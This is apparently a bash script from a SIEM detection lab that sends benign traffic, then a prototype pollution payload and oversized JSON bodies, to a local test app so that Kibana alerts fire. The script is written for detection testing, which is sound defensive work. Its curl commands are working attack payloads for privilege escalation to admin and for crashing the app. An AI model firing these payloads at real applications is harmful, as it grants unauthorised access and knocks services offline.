#!/usr/bin/env bash
# Step 3: fire benign traffic + the prototype pollution attack at the monitored
# app, so the SIEM has both normal and malicious events to reason about.
# Usage: ./attack.sh [app_url]   (default http://localhost:3000)
set -euo pipefail
APP="${1:-http://localhost:3000}"
say() { printf '\n\033[1;36m==> %s\033[0m\n' "$*"; }

say "Benign traffic — normal profile updates and an honest (denied) admin probe"
for n in alice bob carol; do
    curl -s -o /dev/null -X POST "$APP/profile" \
        -H 'Content-Type: application/json' -d "{\"name\":\"$n\",\"theme\":\"dark\"}"
done
curl -s "$APP/admin"; echo   # expect DENIED

say "The ATTACK — prototype pollution payload in the profile body"
curl -s -X POST "$APP/profile" \
    -H 'Content-Type: application/json' \
    -d '{"name":"mallory","__proto__":{"isAdmin":true}}'; echo

say "Post-exploitation — /admin now grants access to anyone"
curl -s "$APP/admin"; echo

say "V8 JSON parser attack (SIMULATED CVE-2026-143945) — oversized bodies crash the parser"
big=$(head -c 2000 /dev/zero | tr '\0' 'A')
for i in 1 2 3; do
    curl -s -o /dev/null -X POST "$APP/import" \
        -H 'Content-Type: application/json' --data-binary "{\"blob\":\"$big\"}" || true
    echo "  sent oversized payload #$i — app crashes and Docker restarts it"
    sleep 4   # let the container respawn before the next hit
done

say "Traffic sent. Give the rules ~1-2 min, then check Kibana -> Security -> Alerts."
